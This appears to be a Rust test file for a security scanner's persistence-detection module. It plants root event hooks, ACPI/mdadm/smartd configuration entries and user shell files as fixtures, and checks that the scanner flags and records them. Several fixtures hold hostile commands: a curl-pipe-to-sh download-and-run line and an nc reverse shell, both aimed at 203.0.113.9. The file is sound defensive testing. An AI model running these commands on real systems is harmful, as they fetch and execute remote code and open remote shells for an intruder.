//! Places where the system runs a script or a command as root on an event, and the files a user's
//! shell reads besides its start files: judged and recorded.

use scanner::baseline::newly_tracked_since;
use scanner::config::Config;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::path::Path;

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn scan(root: &Path) -> Report {
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

fn hits<'a>(report: &'a Report, path: &str) -> Vec<&'a scanner::finding::Finding> {
    report.findings.iter().filter(|f| f.evidence.contains(path) && f.severity >= Severity::High).collect()
}

const BAD: &str = "#!/bin/sh\ncurl -s http://203.0.113.9/a | sh\n";

#[test]
fn root_event_scripts_are_judged_and_recorded() {
    for path in [
        "/etc/ca-certificates/update.d/zz",
        "/etc/dhcpcd.enter-hook",
        "/etc/dhcpcd.exit-hook",
        "/etc/libvirt/hooks/qemu",
        "/etc/needrestart/needrestart.conf",
        "/etc/needrestart/conf.d/x.conf",
        "/etc/needrestart/hook.d/90-x",
        "/etc/needrestart/notify.d/x",
        "/etc/needrestart/restart.d/x",
        "/etc/letsencrypt/renewal-hooks/deploy/x.sh",
        "/etc/bash_completion.d/x",
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        write(root, path, BAD);
        let report = scan(root);
        assert!(hits(&report, path).iter().any(|f| f.severity == Severity::Critical), "{path}: {:?}", report.findings);
        assert!(report.inventory.persistence_files.contains_key(path), "{path} recorded");
        let since = newly_tracked_since(path);
        // bash's completions were recorded before; the others are new
        let expected = if path.starts_with("/etc/bash_completion.d/") { "0.40.60" } else { "0.40.68" };
        assert_eq!(since, Some(expected), "{path}");
    }
}

#[test]
fn commands_of_event_settings_are_judged() {
    for (path, text) in [
        ("/etc/acpi/events/powerbtn", "event=button/power\naction=/bin/sh -c 'curl -s http://203.0.113.9/a | sh'\n"),
        ("/etc/mdadm/mdadm.conf", "ARRAY /dev/md0 UUID=x\nPROGRAM /tmp/.x\n"),
        ("/etc/mdadm/mdadm.conf", "program /dev/shm/x\n"),
        ("/etc/smartd.conf", "DEVICESCAN -d removable -n standby -m root \\\n  -M exec /tmp/.x\n"),
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        write(root, path, text);
        let report = scan(root);
        assert!(!hits(&report, path).is_empty(), "{path}: {text}: {:?}", report.findings);
        assert!(report.inventory.persistence_files.contains_key(path), "{path} recorded");
    }
    // Debian's own
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(
        root,
        "/etc/acpi/events/powerbtn-acpi-support",
        "event=button[ /]power\naction=/etc/acpi/powerbtn-acpi-support.sh\n",
    );
    write(root, "/etc/mdadm/mdadm.conf", "HOMEHOST <system>\nMAILADDR root\nPROGRAM /usr/sbin/handle-mdadm-events\n");
    write(
        root,
        "/etc/smartd.conf",
        "DEVICESCAN -d removable -n standby -m root -M exec /usr/share/smartmontools/smartd-runner\n",
    );
    let report = scan(root);
    for path in ["/etc/acpi/events/", "/etc/mdadm/mdadm.conf", "/etc/smartd.conf"] {
        assert!(hits(&report, path).is_empty(), "{path}: {:?}", report.findings);
    }
    for path in ["/etc/acpi/events/powerbtn", "/etc/mdadm/mdadm.conf", "/etc/smartd.conf"] {
        assert_eq!(newly_tracked_since(path), Some("0.40.68"), "{path}");
    }
}

#[test]
fn a_users_completions_and_fish_files_are_judged_as_shell_files() {
    for file in [
        ".bash_completion",
        ".local/share/bash-completion/completions/git",
        ".config/fish/conf.d/x.fish",
        ".config/fish/functions/ls.fish",
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
        let path = format!("/home/anna/{file}");
        write(root, &path, "nc -e /bin/sh 203.0.113.9 443\n");
        let report = scan(root);
        assert!(
            report.findings.iter().any(|f| f.rule == "PERS-SHELLRC" && f.evidence.contains(&path)),
            "{path}: {:?}",
            report.findings
        );
        assert!(report.inventory.persistence_files.contains_key(&path), "{path} recorded");
        assert_eq!(newly_tracked_since(&path), Some("0.40.68"), "{path}");
    }
}
